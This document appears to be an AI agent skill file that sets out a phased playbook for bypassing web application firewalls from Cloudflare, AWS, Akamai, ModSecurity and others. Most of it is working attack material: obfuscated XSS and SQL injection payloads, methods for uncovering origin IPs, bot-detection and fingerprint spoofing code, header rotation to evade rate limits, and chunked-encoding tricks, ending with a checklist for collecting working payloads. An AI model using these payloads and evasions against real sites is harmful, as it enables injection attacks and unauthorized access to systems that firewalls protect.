---
name: waf-bypass
description: "Comprehensive WAF bypass techniques for Cloudflare, AWS WAF, Akamai, Imperva, ModSecurity, F5, Fortinet, and custom WAFs. Includes fingerprinting, bypass payloads, rate limit evasion, and automation detection bypass."
---

# WAF Bypass - Deep Research & Techniques

Comprehensive Web Application Firewall bypass techniques based on real-world research, bug bounty findings, and security conference presentations.

## References

- Cloudflare WAF bypass research (various bug bounty reports)
- "WAF Bypass Techniques" - Black Hat presentations
- PayloadsAllTheThings WAF section
- Real bug bounty reports on HackerOne/Bugcrowd

---

## PHASE 1: WAF Detection & Fingerprinting

### 1.1 WAF Detection Methods

**HTTP Response Headers:**
```bash
# Cloudflare
cf-ray: xxxxx
cf-cache-status: xxx
server: cloudflare
cf-request-id: xxx

# AWS WAF/CloudFront
x-amz-cf-id: xxx
x-amzn-trace-id: xxx
server: CloudFront

# Akamai
x-akamai-transformed: xxx
akamai-grn: xxx
server: AkamaiGHost

# Imperva/Incapsula
x-cdn: Incapsula
x-iinfo: xxx
visid_incap_xxx

# F5 BIG-IP
server: BigIP
X-Cnection: close

# Sucuri
x-sucuri-id: xxx
server: Sucuri/Cloudproxy

# Barracuda
barra_counter_session
server: Barracuda

# ModSecurity
server: Apache (usually with specific error messages)
```

**Triggering WAF Responses:**
```bash
# Generic payload to trigger WAF
curl -s "https://target.com/?test=<script>alert(1)</script>"
curl -s "https://target.com/?test=' OR 1=1--"
curl -s "https://target.com/" -H "User-Agent: sqlmap"

# Check response codes
403 Forbidden
406 Not Acceptable
429 Too Many Requests
503 Service Unavailable
```

### 1.2 WAF Fingerprinting Tools

```bash
# wafw00f
wafw00f https://target.com

# nmap
nmap --script http-waf-detect -p 80,443 target.com
nmap --script http-waf-fingerprint -p 80,443 target.com

# Manual header inspection
curl -sI https://target.com | grep -iE "server|cf-|x-|via"
```

---

## PHASE 2: Cloudflare Bypass

### 2.1 Finding Origin IP

**DNS History:**
```bash
# SecurityTrails
https://securitytrails.com/domain/target.com/history/a

# ViewDNS
https://viewdns.info/iphistory/?domain=target.com

# DNSDumpster
https://dnsdumpster.com/

# Censys
https://search.censys.io/search?resource=hosts&q=services.http.response.headers.server%3A+%22target.com%22

# Shodan
https://www.shodan.io/search?query=ssl.cert.subject.cn%3A%22target.com%22+200
```

**Certificate Search:**
```bash
# Search for certificates
https://crt.sh/?q=%.target.com

# Find IP from cert
openssl s_client -connect target.com:443 | openssl x509 -noout -text | grep -i issuer
```

**Email Headers:**
```
# Send email to target, check headers for originating IP
Received: from [origin-ip] ...
X-Originating-IP: xxx
```

**Subdomain Enumeration:**
```bash
# Dev/staging may not be behind CF
dev.target.com
staging.target.com
api.target.com
mail.target.com
direct.target.com
origin.target.com
```

**MX/SPF Records:**
```bash
dig MX target.com
dig TXT target.com | grep -i spf
```

### 2.2 Cloudflare Scraper/Challenge Bypass

**cloudscraper (Python):**
```python
import cloudscraper

scraper = cloudscraper.create_scraper(
    browser={
        'browser': 'chrome',
        'platform': 'windows',
        'mobile': False
    }
)

# Handles JS challenges automatically
response = scraper.get("https://target.com/")
```

**FlareSolverr (Docker):**
```bash
docker run -d \
  --name=flaresolverr \
  -p 8191:8191 \
  -e LOG_LEVEL=info \
  ghcr.io/flaresolverr/flaresolverr:latest

# API call
curl -L -X POST 'http://localhost:8191/v1' \
-H 'Content-Type: application/json' \
--data-raw '{
  "cmd": "request.get",
  "url":"https://target.com/",
  "maxTimeout": 60000
}'
```

**cfscrape (Node.js):**
```javascript
const cloudscraper = require('cloudscraper');

cloudscraper.get('https://target.com/')
  .then(response => console.log(response))
  .catch(error => console.error(error));
```

**Browser Automation:**
```python
from selenium import webdriver
from selenium.webdriver.chrome.options import Options

options = Options()
options.add_argument('--headless')
options.add_argument('--disable-blink-features=AutomationControlled')
options.add_experimental_option("excludeSwitches", ["enable-automation"])
options.add_experimental_option('useAutomationExtension', False)

driver = webdriver.Chrome(options=options)
driver.execute_cdp_cmd('Page.addScriptToEvaluateOnNewDocument', {
    'source': 'Object.defineProperty(navigator, "webdriver", {get: () => undefined})'
})

driver.get("https://target.com/")
```

**Playwright/Puppeteer with Stealth:**
```javascript
const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
puppeteer.use(StealthPlugin());

const browser = await puppeteer.launch({headless: true});
const page = await browser.newPage();
await page.goto('https://target.com/');
```

### 2.3 Cloudflare WAF Bypass Payloads

**XSS Bypasses:**
```html
<!-- URL encoding -->
%3Cscript%3Ealert(1)%3C/script%3E

<!-- HTML entities -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

<!-- Unicode encoding -->
<img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>

<!-- Mixed case + newlines -->
<sCr%0aiPt>alert(1)</scRiPt>

<!-- Event handlers without spaces -->
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>

<!-- Obfuscated event handlers -->
<img src=x onerror="a]lert(1)".replace('a]','a')>

<!-- Template literals (ES6) -->
<script>alert`1`</script>

<!-- Constructor bypass -->
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=self['al'+'ert'](1)>
<img src=x onerror=top['al'+'ert'](1)>

<!-- Using atob -->
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>

<!-- Cloudflare specific bypasses (2024-2026) -->
<a href=javas%09cript:alert(1)>click</a>
<img src=x onerror=&#x61;lert(1)>
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

**SQLi Bypasses:**
```sql
-- URL encoding
%27%20OR%20%271%27%3D%271

-- Mixed encoding
'%20OR%201%3d1--%20-

-- Comments
'/**/OR/**/1=1--
'/*!50000OR*/1=1--

-- Newlines and tabs
'%0aOR%0a1=1--%0a-
'%09OR%091=1--%09-

-- Scientific notation
' OR 1e0=1e0--

-- Case variation
' oR 1=1--
' Or 1=1--

-- Alternative keywords
' || 1=1--
' && 1=1--

-- Unicode
' OR '1'='1'--
' ＯＲ '1'='1'--  (fullwidth)

-- Cloudflare specific SQLi bypasses
'/**/union/**/select/**/1,2,3--
%27%2b(select*from(select(sleep(5)))a)%2b%27
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--
```

### 2.4 Cloudflare Rate Limit Bypass

**Header Manipulation:**
```bash
# Rotate these headers
X-Forwarded-For: random-ip
X-Real-IP: random-ip
X-Originating-IP: random-ip
X-Client-IP: random-ip
X-Forwarded: random-ip
Forwarded-For: random-ip
True-Client-IP: random-ip
CF-Connecting-IP: random-ip (may not work)
```

**Request Variation:**
```bash
# Path variations
/api/endpoint
/api/endpoint/
/api/endpoint?
/api/endpoint#
/api/./endpoint
/api//endpoint
/API/ENDPOINT
```

---

## PHASE 3: AWS WAF Bypass

### 3.1 AWS WAF Characteristics
- Uses regex-based rules
- Core Rule Set (CRS) based
- Rate-based rules

### 3.2 Bypass Techniques

**XSS:**
```html
<img src=x onerror="a]l]e]r]t(1)".replace(/]/g,'')>
<svg/onload=eval(atob('YWxlcnQoMSk='))>
<input/onfocus="eval(atob('YWxlcnQoMSk='))" autofocus>
```

**SQLi:**
```sql
-- Unicode normalization
' UNION SELECT * FROM users--
' Ｕｎｉｏｎ SELECT * FROM users--

-- Comment obfuscation
'/**/UNION/**/SELECT/**/1,2,3--

-- Hex encoding
' UNION SELECT 0x61646d696e--
```

---

## PHASE 4: Akamai WAF Bypass

### 4.1 Characteristics
- Kona Site Defender
- Bot Manager
- Strong JavaScript challenges

### 4.2 Bypass Techniques

**XSS:**
```html
<img src=1 onerror=confirm(1)>
<svg/onload=confirm(1)>
<body/onpageshow=confirm(1)>
<input/onfocus=confirm(1)/autofocus>
```

**SQLi:**
```sql
' or 1=1--
' OR/**/'1'='1'--
'/**/or/**/1=1--
```

---

## PHASE 5: ModSecurity (CRS) Bypass

### 5.1 Core Rule Set Levels
- Paranoia Level 1-4 (higher = stricter)
- Many bypasses exist for PL1-2

### 5.2 Bypass Techniques

**XSS (PL1-2):**
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onpageshow=alert(1)>
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>
```

**SQLi (PL1-2):**
```sql
' or '1'='1
' or 1=1 --
1' and '1'='1
1' || '1'='1
1' && 1=1 --
```

---

## PHASE 6: Generic WAF Bypass Techniques

### 6.1 HTTP Parameter Pollution (HPP)

```
# Bypass filters by parameter pollution
?id=1&id=2 UNION SELECT-- -

# Different servers handle differently:
# - PHP: takes last value
# - ASP.NET: concatenates
# - JSP: takes first value
```

### 6.2 HTTP Method Tampering

```bash
# Try different methods
GET /admin HTTP/1.1
POST /admin HTTP/1.1
PUT /admin HTTP/1.1
PATCH /admin HTTP/1.1
DELETE /admin HTTP/1.1
OPTIONS /admin HTTP/1.1
HEAD /admin HTTP/1.1
TRACE /admin HTTP/1.1
CONNECT /admin HTTP/1.1

# Custom methods
GETS /admin HTTP/1.1
POSTS /admin HTTP/1.1
```

### 6.3 Protocol Version Tricks

```bash
# HTTP/0.9 (no headers)
GET /admin
(no HTTP/1.x header)

# HTTP/2 specific bypasses
(use with --http2 in curl)
```

### 6.4 Chunked Transfer Encoding

```http
POST /api/endpoint HTTP/1.1
Transfer-Encoding: chunked

7
test=1'
4
 OR 
3
1=1
0
```

### 6.5 Content-Type Manipulation

```bash
# Try different content types
Content-Type: application/json
Content-Type: application/x-www-form-urlencoded
Content-Type: multipart/form-data
Content-Type: text/plain
Content-Type: text/xml
Content-Type: application/xml
```

### 6.6 Encoding Chains

```
# Single encoding
%27 (single quote)

# Double encoding
%2527

# Triple encoding
%252527

# Mixed encoding
%u0027
\x27
\u0027
&#39;
&#x27;
&apos;
```

### 6.7 Null Byte Injection

```
test%00<script>alert(1)</script>
test.php%00.jpg
' OR 1=1--%00
```

### 6.8 Unicode Normalization

```
# Fullwidth characters
ＵＮＩＯＮｻＥＬＥＣＴ
＜ｓｃｒｉｐｔ＞

# Overlong UTF-8
%c0%af (/)
%e0%80%af (/)
```

---

## PHASE 7: Automation Detection Bypass

### 7.1 Browser Fingerprinting Bypass

**Navigator Properties:**
```javascript
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'plugins', {get: () => [1, 2, 3, 4, 5]});
Object.defineProperty(navigator, 'languages', {get: () => ['en-US', 'en']});
```

**Canvas Fingerprint Randomization:**
```javascript
const originalGetContext = HTMLCanvasElement.prototype.getContext;
HTMLCanvasElement.prototype.getContext = function(type) {
  const context = originalGetContext.apply(this, arguments);
  if (type === '2d') {
    const originalGetImageData = context.getImageData;
    context.getImageData = function() {
      const imageData = originalGetImageData.apply(this, arguments);
      // Slightly modify pixel data
      for (let i = 0; i < imageData.data.length; i += 4) {
        imageData.data[i] ^= 1;
      }
      return imageData;
    };
  }
  return context;
};
```

### 7.2 TLS Fingerprint Bypass

**Using curl-impersonate:**
```bash
curl_chrome110 https://target.com/
curl_firefox108 https://target.com/
```

**JA3 Fingerprint Randomization:**
```bash
# Use different TLS libraries
# requests with custom adapters
# httpx with specific cipher suites
```

### 7.3 IP Rotation

```python
import requests
from itertools import cycle

proxies = [
    "http://proxy1:port",
    "http://proxy2:port",
    "http://proxy3:port"
]

proxy_pool = cycle(proxies)

for url in urls:
    proxy = next(proxy_pool)
    response = requests.get(url, proxies={"http": proxy, "https": proxy})
```

---

## PHASE 8: Tools

| Tool | Purpose |
|------|---------|
| cloudscraper | Cloudflare JS challenge bypass |
| FlareSolverr | Cloudflare/DDoS-Guard bypass proxy |
| curl-impersonate | TLS fingerprint spoofing |
| wafw00f | WAF detection |
| bypass-firewalls-by-DNS-history | Find origin IPs |
| Cloudmare | Cloudflare bypass |
| censys/shodan | Find origin servers |
| puppeteer-extra-stealth | Browser automation stealth |

---

## Completion Checklist

- [ ] WAF identified and fingerprinted
- [ ] Origin IP search attempted
- [ ] Challenge bypass method identified
- [ ] Payload bypass techniques tested
- [ ] Rate limit bypass attempted
- [ ] All findings documented with working payloads
